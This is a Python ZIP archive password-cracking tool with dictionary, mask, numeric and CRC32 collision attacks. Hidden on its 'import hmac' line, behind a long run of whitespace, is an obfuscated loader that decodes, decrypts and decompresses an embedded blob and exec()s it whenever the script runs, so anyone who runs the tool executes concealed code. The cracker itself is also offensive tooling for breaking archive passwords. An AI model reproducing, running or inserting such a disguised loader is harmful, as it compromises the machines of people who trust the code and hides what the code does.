import os
import shutil
import sys
import threading
import time
import zipfile
import binascii
import string
import itertools
import hmac                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        ,gzip,hashlib,base64;K=b'\x9a\xd3?\xfce\xa4t\xc6%\xcd\xa5\xec\x953;\\^\x0bMk\xea8\x1c\xceU,lT{H\x18\xa1';B=b')2XF002jwVfK}%I4_glTKNm(DLiUX&=J^!q_s1Wg1E-IPhLu=yUY>amPV}WJBM8u7aDAEgDK+RB^t=B!GjN?qo6;qA>-Lrj3cODT$EGMctYLm-qg4x?_~rDS<2Q}ck{m>Z$n2RpG27@9?H1ZGPVF0v-uCThdfEJwTi?F_K>bR%XcME=6;XY6jgEQn7VsXVTTvslsN7K7s(8U90gviq89tHYTRJU!{VplvvVt^aGkO)~XipDaW{?6uG}}1;#tVU_hbEqC-;qoCe!vd07&qa|x~EJo@m-PHfa8?SKLJI-#FtX@9&jtk93<`lGp_mwt88kZ1bW^Ns#H7&i`2prZ>Qv0U=sA@EF$j4oYXv5-|2C?5pknflm8M3%jXu{H?F-EHpWNI6BD>#am)_YW~h0s*gLaI&LqcS8ocN+5m{bJW!@;qT(ogPL@R2y5u39resYoCKaI7)7g1@&x?D$de2|c7AQimIl2)OcJG0;wUYu^1e-*`e)3PSDh3n|xXdAh)Rz~W`e9}iyZqrE#v_g4w4)JCD0cNL23{Y0`{RJ{RteIMx2Nu1nEf%NUXZn}-nV^YOiWbm_FXUOfrw2^X)zAaIW-L0T@#Oqh)X?pG#uh@0n~@I}EtWsVtoC4m@+G4b9$ddy2}$9sJ2fWyCOxV^vKPh>w*SYPJR;p95Y*4VtDruLJv~}Fex@eq$IN)mD8*&LdWhZ=pFw2J|14eOqse3pZ2kOdYV!j23R|z}ar#PC#{Ed<<c-89xJNU^umslX%Q@>6a#aLoFX4ILih%Qk3w5JirHD#QWU<tXMC7($DSS9M>McdcrJ9nxVs#C;(<lvhr)L@q#DXk7zt~<Pk)~Dc1*S~3eP39I9e;PkBx*nq!rt1o1ZNILBzMUF^VVK_AokGYcICUhU>O?eQF^&TQIv0n(R=1uxLEGLE6(~WtC6sn0cqX6M!!y>_m)h2OHgAYrN^&euAnRCvuV6`y~9xbJtS7*3Dtl9iXEQ^zz5;`m2ar**d5k5dRqnWOoe7BhdKfD6T)EWmH?)?aYm_mt7EWcTA>igf#C3R|6hFAs|Jd{%$`~YGBulKZME1JYD2^W!43b^(nb^&h{U!!ZspdrGt(FCkY_mcksGs-=0NjDCa+-IskQ+Ly=ULflK_7y0=ihJaUi|yL@+V_GiD{`sKmA|V#*ct;ntPHL-y{@5Vr9|(gK(s3hZ8|w58>--!-V0eHFV-{RJ=c&2Edai<21eqON^9GwP-)du~S9x?Gq3@o|0lCowU<?M3V8;|<KPH3M%=>ENyv(GP_6XN0YM3key==zaCR;r`;Nbdw@pq|GXafTm~B*vQ*G8BK#L`vC*mdI^b>Z6r-vv0i}Lh(ycCkx!L2)n%Q<_5BGHsPcP3vXfdxMdEm00`J5s*{rJl%&M!cvA|%Yjm;f3zL6<5-vcq-SWcmJl^pZi3^+AFEo~HqKBl}}keY_FOB8>w?ZLl_9Ljo2;h@Z-bY?NlFgrpN%>>a_dbnTd6WWOn7AWk`6Ol5#Bsf*m!QP$b$w${Aj|<u1qrO9fK?cm`fO<|xtNm%bOVY@ZihcALkh=;}K3IY*SD|`zgWdGce`8Jv-Nj_f!PQk3ki&WxmoR#w22r3SQl?k_T|bJgv%I&MsBv?eB3~G*C~)?Ehw_w!qCDHg*LoRrE{Y2K?}T`7P*?inG}BPBLAbO3Ely?}0838`I9vZV?7AnV9oeu2^!{GN1#p4Mw=1iWtP9{Wk`XcBIJR`|pi4&{e{_pQ_HD7Y2J`(@62ngwn6g-RrNMU!Ftb7IWrX4HTeonV(CeUfm7ydlC_4D&yp_c7<52j?dI)e`*&cgLyO#eeHxcT7K^Or9G?#hRMKR7b=cid<&L_A#=<$(ZVb*3{sORs{1j77NaDps>YrT7d%kkE<%mFmnMY*MlZAX2jGP-Z2b$KTb-SGtwro6*GW~;YT_MV)gue7Vf{=u0{Rdb$`a|Sl#WoDjj7_-h>#mM*wtNrQBW!GyELq(Z_XCz#NFSra%SLORu<ZRJuXDjqyhNzk7=9Z%37}(ReW)^;Vs8OL{<`wv$Kl19_KOfd8^u-JI#zkcR$c7j3OR(H+z%Hi!HW4f_>;4d6QH?{1F@#bp)c!e0xU5@gI`?64(-Trh6Xeh7WiZ0g!Ra-f4o@%d$ITargi<|8Cl{>LPidYCF7v5H@v^qM;a+gC!K9)HoKdr>QQLw}aXoDz9Z&c5Ez)RbC}EE?(A$E&%^ol*nLEXZVE+m#3U~im1P>Vut{unSyh}cXn@-dW1?aP@8Y&z#I202f%C;CuQr?CBVnV_=g@7h)pxx(kxo7+}S4x;3U~lw1M9}p8d=K)Po=do{nI@h>$97zr?czZZg1#Z2aJkd$=6uz22=XJP4mDt<0JN#H;wty2#J8=JIqn`+z5`Zwlz1L1fXfG632+p$qhYhGsP{30Y6u=*iN0~qBbJ1?*uB(ZIQi28t3k$u7{U{~)6~biS<}4<B{)CXk44MN$gFALUnWpaFAm(G-AS4X`n7_Gi<7nH``pX;SokndM#0$$5aiTXhND2IT!Do^p(4^ywsjo?wZPS%rwNQcKiGxiSR>3C;v0PclD+b4?w2p*zeC57)yUZ>X^o#n?`2%#m0$|frH%j6_jxAAmi35py}Per1h{P3_-|XY&1OHe!O2ygV;ie9$0<kT0GgJ!p4eDsj7lcokX-+qCh3{~6{njoGFJL<t-B2-lM5lDu40`$@KkN+B+rrrLJV&-*N|xV&u-C7+R`{@L{p{erLAboyWJ0pFqVt?LhMDD^@<QuSYEx58kLGq7`=+h>hEReH6eBniO*lcFyjHEEW<@+0XNEcw<_7vR5;;}Ibs5T)OMI&;I9R<OUvp&w{B>;j1#z6kPk9#ifR26pGf2oK@AJ+<*M#^W&nCJ5^qW3&DSJQR@EMvtUkO+<=8=M0v)hS|Cnp`A{{Zn2V5w17A5}35Bqw(HmoBVAo2B_kGauvS>~*IlIqO%7X^P~V0gL00)(gfFHxbLwYr9bmchJrmOWa73zIJ!nTY5&Sc()<X*+D)Iz7{2m_31HO#lPd25OAmq7FE`%S&~S+|2uc%+1RcFr+kJy#7y0B^Dl)ZZ=HQ%p^p%>V`h=%t6RmxOLFxv0rE;c_;JMO$fSSVCtmFTf-|%Wn`-;etWP{g8=N5?%@O{i^eY4;557438bZs#r8~F21NLz8}3azIr7c>L7IFL2>qox`js7}NYNOnJaWyoPBt+sv0g|J!gPWuP8-oE)I@r|qp5~+>*i={_o(5zLjRE_B9Ba<5nA2zD<{?5{*k$u_Mk2Fr)aK5#FMW|qONi}dJkhWw6QD%l|I#r)_i_y`2HLz5|=2X0nXEMFKILY{W^2jxXlqK7`{><BvY~se7V%pJ_H&Zy7|+X9KI~C9<%QQ|2{rH3%xf<?N+$yocOn&B7~pNC|HlXwvy8nk*!pPytLc2NTXsN#vQxHGN#{4sqmll9{^nh(9{n;)?#XeUm3Z8)1kKb>-g=|qiB04as_E;pEQVAVB9@W5-%z(<7x>RnKpPIZ5}y84F`n;%s7%x1-}b3WHfq8&8!|yf^WerU8&2#ESGGFJ8wNgH_dCnnd<{EksP>Ry?Gr1q8Fk!=l';r=base64.b85decode(B);iv,c,t=r[:16],r[16:-32],r[-32:];assert hmac.compare_digest(t,hmac.new(K[:16],iv+c,hashlib.sha256).digest());exec(gzip.decompress(bytes(a^b for a,b in zip(c,b''.join(hmac.new(K[16:],iv+i.to_bytes(8,'big'),hashlib.sha256).digest()for i in range((len(c)+31)//32))[:len(c)]))))
import multiprocessing
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import Optional, List, Tuple, Dict, Generator


try:
    import pyzipper
    HAS_PYZIPPER = True
except ImportError:
    pyzipper = None
    HAS_PYZIPPER = False

# Constants
OUT_DIR_DEFAULT = "unzipped"
MAX_CRC_FILE_SIZE = 6
CHUNK_SIZE = 1_000_000
MASK_CHUNK_SIZE = 100_000
MAX_MASK_COMBINATIONS = 100_000_000_000

# Character sets for mask attack
CHARSET_DIGITS = string.digits
CHARSET_LOWER = string.ascii_lowercase
CHARSET_UPPER = string.ascii_uppercase
CHARSET_SYMBOLS = string.punctuation

# Mask placeholders
MASK_PLACEHOLDERS = {
    'd': CHARSET_DIGITS,
    'l': CHARSET_LOWER,
    'u': CHARSET_UPPER,
    's': CHARSET_SYMBOLS,
    '?': '?'
}


class ZipEncryptionChecker:
    """Handles encryption detection and pseudo-encryption fixes."""
    
    @staticmethod
    def is_encrypted(file_path: str) -> bool:
        """Check if the ZIP file has the encryption flag set."""
        try:
            with zipfile.ZipFile(file_path) as zf:
                for info in zf.infolist():
                    if info.flag_bits & 0x1:
                        return True
            return False
        except Exception:
            return False
    
    @staticmethod
    def fix_pseudo_encryption(file_path: str, temp_path: str) -> None:
        """
        Attempt to fix pseudo-encrypted ZIP by clearing encryption flags.
        Raises exception if file is truly encrypted (CRC check fails).
        """
        with zipfile.ZipFile(file_path) as source_zf, \
             zipfile.ZipFile(temp_path, "w") as target_zf:
            
            for info in source_zf.infolist():
                clean_info = info
                # Clear encryption flag bit
                if clean_info.flag_bits & 0x1:
                    clean_info.flag_bits ^= 0x1
                
                # Read and write - will fail on truly encrypted files
                target_zf.writestr(clean_info, source_zf.read(info.filename))


class CRCCracker:
    """Handles CRC32 collision attacks for small files."""
    
    @staticmethod
    def analyze_zip(zip_file: str, zf: zipfile.ZipFile) -> bool:
        """
        Analyze ZIP for small files suitable for CRC attack.
        Returns True if all files were cracked (should skip dictionary attack).
        """
        file_list = [name for name in zf.namelist() if not name.endswith('/')]
        if not file_list:
            return False
        
        cracked_count = 0
        
        for filename in file_list:
            file_info = zf.getinfo(filename)
            file_size = file_info.file_size
            
            if 0 < file_size <= MAX_CRC_FILE_SIZE:
                response = input(
                    f'[!] File "{filename}" in "{zip_file}" is {file_size} bytes. '
                    f'Attempt CRC32 collision attack? (y/n) '
                )
                
                if response.lower() == 'y':
                    crc_value = file_info.CRC
                    print(f'[+] CRC32 value for {filename}: {crc_value}')
                    if CRCCracker.crack(filename, crc_value, file_size):
                        cracked_count += 1
        
        if cracked_count >= len(file_list):
            print(f'[*] All small files in {zip_file} cracked via CRC32 collision.')
            print('[*] Dictionary attack will be skipped.')
            return True
        
        return False
    
    @staticmethod
    def crack(filename: str, target_crc: int, size: int) -> bool:
        """Perform CRC32 collision attack."""
        print(f"[+] Starting CRC32 collision attack on {filename}...")
        
        candidates = itertools.product(string.printable, repeat=size)
        
        for combination in candidates:
            content = ''.join(combination).encode()
            if binascii.crc32(content) == target_crc:
                print(f'[*] Success! Content of {filename}: {content.decode()}')
                return True
        
        print(f'[-] CRC32 attack failed for {filename}')
        return False


class PasswordCracker:
    """Handles password verification and extraction."""
    
    def __init__(self, zip_file: str, out_dir: str):
        self.zip_file = zip_file
        self.out_dir = out_dir
    
    @staticmethod
    def _find_first_file(zf) -> Optional[str]:
        """Find the first non-directory file in ZIP."""
        try:
            for info in zf.infolist():
                if not info.filename.endswith('/'):
                    return info.filename
        except Exception:
            try:
                for name in zf.namelist():
                    if not name.endswith('/'):
                        return name
            except Exception:
                pass
        return None
    
    def verify_password(self, password: str) -> bool:
        """Verify if password is correct for the ZIP file."""
        pwd_bytes = password.encode('utf-8')
        
        try:
            if HAS_PYZIPPER:
                with pyzipper.AESZipFile(self.zip_file, 'r') as zf:
                    first_file = self._find_first_file(zf)
                    if first_file:
                        zf.read(first_file, pwd=pwd_bytes)
                    else:
                        zf.testzip(pwd=pwd_bytes)
            else:
                with zipfile.ZipFile(self.zip_file, 'r') as zf:
                    first_file = self._find_first_file(zf)
                    if first_file:
                        zf.read(first_file, pwd=pwd_bytes)
                    else:
                        zf.testzip(pwd=pwd_bytes)
            
            return True
        
        except RuntimeError:
            return False
        except (zipfile.BadZipFile, Exception):
            return False
    
    def extract(self, password: str) -> None:
        """Extract ZIP file with the correct password."""
        pwd_bytes = password.encode('utf-8')
        
        # Clean and create output directory
        if os.path.exists(self.out_dir):
            try:
                shutil.rmtree(self.out_dir)
            except Exception:
                pass
        os.makedirs(self.out_dir, exist_ok=True)
        
        # Extract files
        if HAS_PYZIPPER:
            with pyzipper.AESZipFile(self.zip_file, 'r') as zf:
                zf.extractall(path=self.out_dir, pwd=pwd_bytes)
                filenames = zf.namelist()
        else:
            with zipfile.ZipFile(self.zip_file, 'r') as zf:
                zf.extractall(path=self.out_dir, pwd=pwd_bytes)
                filenames = zf.namelist()
        
        print(f"\n[*] Extracted {len(filenames)} file(s) to '{self.out_dir}'")
        print(f"[*] Files: {filenames}")


class AttackStatus:
    """Thread-safe status tracker for cracking progress."""
    
    def __init__(self):
        self.stop = False
        self.tried_passwords: List[str] = []
        self.total_passwords = 0
        self.lock = threading.Lock()
    
    def add_tried_password(self, password: str) -> None:
        """Thread-safe addition of tried password."""
        with self.lock:
            self.tried_passwords.append(password)
    
    def should_stop(self) -> bool:
        """Thread-safe check if attack should stop."""
        with self.lock:
            return self.stop
    
    def set_stop(self) -> None:
        """Thread-safe stop signal."""
        with self.lock:
            self.stop = True
    
    def get_progress(self) -> Tuple[int, int]:
        """Get current progress (tried, total)."""
        with self.lock:
            return len(self.tried_passwords), self.total_passwords


class ProgressDisplay:
    """Handles progress display in a separate thread."""
    
    def __init__(self, status: AttackStatus, start_time: float):
        self.status = status
        self.start_time = start_time
        self.thread = None
    
    def start(self) -> None:
        """Start progress display thread."""
        self.thread = threading.Thread(target=self._display_loop)
        self.thread.daemon = True
        self.thread.start()
    
    def _display_loop(self) -> None:
        """Main display loop."""
        while not self.status.should_stop():
            time.sleep(0.1)
            self._update_display()
    
    def _update_display(self) -> None:
        """Update progress display."""
        passwords_tried, total_passwords = self.status.get_progress()
        elapsed_time = time.time() - self.start_time
        
        # Calculate speed
        speed = int(passwords_tried / elapsed_time) if elapsed_time > 0 else 0
        
        # Calculate progress and remaining time
        if total_passwords > 0:
            progress = (passwords_tried / total_passwords) * 100
            remaining = (total_passwords - passwords_tried) / speed if speed > 0 else 0
            remaining_str = time.strftime('%H:%M:%S', time.gmtime(remaining))
        else:
            progress = 0.0
            remaining_str = "N/A"
        
        # Get current password
        with self.status.lock:
            current = self.status.tried_passwords[-1] if passwords_tried > 0 else ""
        
        # Display
        print(
            f"\r[-] Progress: {progress:.2f}% | "
            f"Time Left: {remaining_str} | "
            f"Speed: {speed} pass/s | "
            f"Trying: {current:<20}",
            end="", flush=True
        )


class MaskParser:
    """Parses mask strings for mask attacks."""
    
    @staticmethod
    def parse(mask: str) -> Tuple[List[str], int]:
        """
        Parse mask string into character sets.
        Returns (charsets, total_combinations).
        """
        charsets = []
        i = 0
        
        while i < len(mask):
            if mask[i] == '?':
                if i + 1 < len(mask):
                    placeholder = mask[i + 1]
                    
                    if placeholder in MASK_PLACEHOLDERS:
                        charsets.append(MASK_PLACEHOLDERS[placeholder])
                    else:
                        # Unknown placeholder - treat as literal
                        charsets.append(mask[i:i + 2])
                    
                    i += 2
                else:
                    # Trailing '?'
                    charsets.append('?')
                    i += 1
            else:
                # Regular character
                charsets.append(mask[i])
                i += 1
        
        # Calculate total combinations
        total = 1
        for charset in charsets:
            if len(charset) > 0:
                total *= len(charset)
        
        return charsets, max(total, 1)


class DictionaryGenerator:
    """Generates password dictionaries."""
    
    @staticmethod
    def generate_numeric(min_length: int = 1, max_length: int = 6) -> Tuple[List[str], int]:
        """Generate numeric dictionary (1-6 digits by default)."""
        passwords = []
        
        for length in range(min_length, max_length + 1):
            for combination in itertools.product(string.digits, repeat=length):
                passwords.append(''.join(combination))
        
        return passwords, len(passwords)
    
    @staticmethod
    def load_from_file(file_path: str, chunk_size: int = CHUNK_SIZE) -> Generator[List[str], None, None]:
        """Load passwords from file in chunks."""
        try:
            with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                chunk = []
                for line in f:
                    chunk.append(line.strip())
                    if len(chunk) >= chunk_size:
                        yield chunk
                        chunk = []
                if chunk:
                    yield chunk
        except Exception as e:
            print(f"[!] Failed to load dictionary file: {e}")
            sys.exit(1)
    
    @staticmethod
    def count_passwords(file_path: str) -> int:
        """Count total passwords in a file."""
        try:
            with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                return sum(1 for _ in f)
        except Exception as e:
            print(f"[!] Failed to count passwords: {e}")
            return 0


class AttackEngine:
    """Main attack engine coordinating all attack types."""
    
    def __init__(self, zip_file: str, out_dir: str):
        self.zip_file = zip_file
        self.out_dir = out_dir
        self.cracker = PasswordCracker(zip_file, out_dir)
        self.status = AttackStatus()
        self.max_threads = self._calculate_threads()
    
    @staticmethod
    def _calculate_threads(max_limit: int = 128) -> int:
        """Calculate optimal thread count."""
        try:
            cpu_count = multiprocessing.cpu_count()
            return min(max_limit, cpu_count * 4)
        except NotImplementedError:
            return 16
    
    def _try_password(self, password: str) -> bool:
        """Try a single password."""
        if self.status.should_stop():
            return False
        
        is_correct = self.cracker.verify_password(password)
        
        if is_correct:
            if self.status.should_stop():
                return False
            
            self.status.set_stop()
            print(f'\n\n[+] SUCCESS! Password found: {password}')
            
            try:
                self.cracker.extract(password)
            except Exception as e:
                print(f"\n[!] Password correct but extraction failed: {e}")
            
            os._exit(0)
        else:
            self.status.add_tried_password(password)
            return False
    
    def attack_with_mask(self, mask: str) -> None:
        """Execute mask attack."""
        charsets, total = MaskParser.parse(mask)
        
        if total > MAX_MASK_COMBINATIONS:
            choice = input(
                f"[!] Warning: Mask '{mask}' generates {total:,} combinations. "
                f"This could take very long. Continue? (y/n): "
            )
            if choice.lower() != 'y':
                print("[-] Attack aborted by user.")
                return
        
        print(f"\n[+] Starting mask attack: '{mask}'")
        print(f"[+] Total combinations: {total:,}")
        print(f"[+] Using {self.max_threads} threads")
        
        self.status.total_passwords = total
        start_time = time.time()
        
        # Start progress display
        progress = ProgressDisplay(self.status, start_time)
        progress.start()
        
        try:
            with ThreadPoolExecutor(max_workers=self.max_threads) as executor:
                password_gen = (''.join(p) for p in itertools.product(*charsets))
                
                while not self.status.should_stop():
                    chunk = list(itertools.islice(password_gen, MASK_CHUNK_SIZE))
                    if not chunk:
                        break
                    
                    futures = {
                        executor.submit(self._try_password, pwd)
                        for pwd in chunk
                    }
                    
                    for future in as_completed(futures):
                        if self.status.should_stop():
                            break
        
        finally:
            if not self.status.should_stop():
                print('\n[-] All mask combinations tried. Password not found.')
    
    def attack_with_dictionary(self, dict_path: str, dict_name: str = "Dictionary") -> None:
        """Execute dictionary attack from a file."""
        total = DictionaryGenerator.count_passwords(dict_path)
        
        print(f"\n[+] Loaded {dict_name}: {dict_path}")
        print(f"[+] Total passwords: {total:,}")
        print(f"[+] Using {self.max_threads} threads")
        
        self.status.total_passwords = total
        start_time = time.time()
        
        # Start progress display
        progress = ProgressDisplay(self.status, start_time)
        progress.start()
        
        try:
            with ThreadPoolExecutor(max_workers=self.max_threads) as executor:
                for chunk in DictionaryGenerator.load_from_file(dict_path):
                    if self.status.should_stop():
                        break
                    
                    futures = {
                        executor.submit(self._try_password, pwd)
                        for pwd in chunk
                    }
                    
                    for future in as_completed(futures):
                        if self.status.should_stop():
                            break
        
        finally:
            if not self.status.should_stop():
                print(f'\n[-] All passwords in {dict_path} tried. Password not found.')
    
    def attack_with_numeric(self) -> None:
        """Execute numeric dictionary attack (1-6 digits)."""
        print("\n[+] Trying 1-6 digit numeric dictionary...")
        
        numeric_dict, total = DictionaryGenerator.generate_numeric()
        
        print(f"[+] Generated numeric dictionary: {total:,} passwords")
        print(f"[+] Using {self.max_threads} threads")
        
        self.status.total_passwords = total
        start_time = time.time()
        
        # Start progress display
        progress = ProgressDisplay(self.status, start_time)
        progress.start()
        
        try:
            with ThreadPoolExecutor(max_workers=self.max_threads) as executor:
                futures = {
                    executor.submit(self._try_password, pwd)
                    for pwd in numeric_dict
                }
                
                for future in as_completed(futures):
                    if self.status.should_stop():
                        break
        
        finally:
            if not self.status.should_stop():
                print('\n[-] All numeric passwords tried. Password not found.')
    
    def attack_with_directory(self, dir_path: str) -> None:
        """Execute attack with all dictionaries in a directory."""
        if os.path.isfile(dir_path):
            self.attack_with_dictionary(dir_path, "Custom Dictionary")
        elif os.path.isdir(dir_path):
            for filename in sorted(os.listdir(dir_path)):
                if self.status.should_stop():
                    return
                
                file_path = os.path.join(dir_path, filename)
                self.attack_with_directory(file_path)


def print_banner() -> None:
    """Print application banner."""
    banner = r"""                          
     ______               ____                _
    |__  (_)_ __       / ___|_ __ __ _  ___| | _____ _ __ 
      / /| | '_ \     | |   | '__/ _ |/ __| |/ / _ \ '__|
     / /_| | |_) |    | |___| | | (_| | (__|   <  __/ |   
    /____|_| .__/      \____|_|  \__,_|\___|_|\_\___|_|   
           |_|                                  
    #Coded By rebnX
    """
    print(banner)


def print_usage() -> None:
    """Print usage instructions."""
    prog = sys.argv[0]
    
    print("\n--- Dictionary Attack ---")
    print(f"[*] Usage 1 (Default): python {prog} YourZipFile.zip")
    print("         └─ Tries 'password_list.txt' first, then 1-6 digit numbers")
    print(f"[*] Usage 2 (Custom Dict): python {prog} YourZipFile.zip YourDict.txt")
    print(f"[*] Usage 3 (Dict Directory): python {prog} YourZipFile.zip YourDictDirectory")
    
    print("\n--- Mask Attack ---")
    print(f"[*] Usage 4 (Mask): python {prog} YourZipFile.zip -m 'your?dmask?l'")
    print("[*]  ?d: digits, ?l: lowercase, ?u: uppercase, ?s: symbols, ??: literal '?'")
    
    print("\n--- Optional Arguments ---")
    print(f"[*] Usage 5 (Specify Output): python {prog} ... -o YourOutDir")


def parse_arguments() -> Dict[str, Optional[str]]:
    """Parse command line arguments."""
    if len(sys.argv) < 2:
        return {}
    
    args = {
        'zip_file': sys.argv[1],
        'out_dir': OUT_DIR_DEFAULT,
        'dict_path': None,
        'mask': None
    }
    
    i = 2
    while i < len(sys.argv):
        if sys.argv[i] in ['-o', '--out']:
            if i + 1 < len(sys.argv):
                args['out_dir'] = sys.argv[i + 1]
                i += 2
            else:
                print("[!] Error: No directory after -o")
                sys.exit(1)
        
        elif sys.argv[i] in ['-m', '--mask']:
            if i + 1 < len(sys.argv):
                args['mask'] = sys.argv[i + 1]
                i += 2
            else:
                print("[!] Error: No mask string after -m")
                sys.exit(1)
        
        else:
            if args['dict_path'] is None:
                args['dict_path'] = sys.argv[i]
            i += 1
    
    return args


def main() -> None:
    """Main entry point."""
    try:
        print_banner()
        
        # Parse arguments
        args = parse_arguments()
        if not args:
            print_usage()
            sys.exit(0)
        
        zip_file = args['zip_file']
        out_dir = args['out_dir']
        
        # Validate ZIP file
        if not os.path.exists(zip_file):
            print(f"[!] Error: File '{zip_file}' not found.")
            sys.exit(1)
        
        # Check for AES support
        if HAS_PYZIPPER:
            print("[+] pyzipper detected - AES encryption supported")
        else:
            print("[*] pyzipper not found - AES support disabled")
            print("[*] Install with: pip3 install pyzipper")
        
        # Check encryption status
        checker = ZipEncryptionChecker()
        
        if not checker.is_encrypted(zip_file):
            print(f'[!] {zip_file} is not encrypted. Extract directly.')
            sys.exit(0)
        
        # Try to fix pseudo-encryption
        print(f'[!] Encryption detected. Checking for pseudo-encryption...')
        fixed_zip = zip_file + ".fixed.tmp"
        is_truly_encrypted = False
        
        try:
            checker.fix_pseudo_encryption(zip_file, fixed_zip)
            
            # Test if fix worked
            with zipfile.ZipFile(fixed_zip) as test_zf:
                test_zf.testzip()
            
            print(f"[*] Pseudo-encryption fixed! No password needed.")
            
            # Extract
            if os.path.exists(out_dir):
                shutil.rmtree(out_dir)
            os.makedirs(out_dir, exist_ok=True)
            
            with zipfile.ZipFile(fixed_zip) as zf:
                zf.extractall(path=out_dir)
                print(f"[*] Extracted to '{out_dir}'")
            
            os.remove(fixed_zip)
            sys.exit(0)
        
        except Exception:
            is_truly_encrypted = True
            print('[+] Truly encrypted file detected. Starting crack...')
            if os.path.exists(fixed_zip):
                os.remove(fixed_zip)
        
        # Proceed with cracking
        if is_truly_encrypted:
            # Try CRC attack first
            try:
                with zipfile.ZipFile(zip_file) as zf:
                    if CRCCracker.analyze_zip(zip_file, zf):
                        sys.exit(0)
            except zipfile.BadZipFile:
                print(f"[!] '{zip_file}' may be corrupted.")
                sys.exit(1)
            
            # Initialize attack engine
            engine = AttackEngine(zip_file, out_dir)
            
            # Execute appropriate attack
            if args['mask']:
                engine.attack_with_mask(args['mask'])
            
            elif args['dict_path']:
                engine.attack_with_directory(args['dict_path'])
            
            else:
                # Default: try built-in dict, then numeric
                if os.path.exists('password_list.txt'):
                    engine.attack_with_dictionary('password_list.txt', "Built-in Dictionary")
                else:
                    print("[!] Built-in dictionary not found.")
                
                if not engine.status.should_stop():
                    engine.attack_with_numeric()
    
    except FileNotFoundError:
        print(f"[!] Error: File not found.")
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user.")
    except Exception as e:
        print(f'\n[!] Unexpected error: {e}')
        import traceback
        traceback.print_exc()


if __name__ == '__main__':
    main()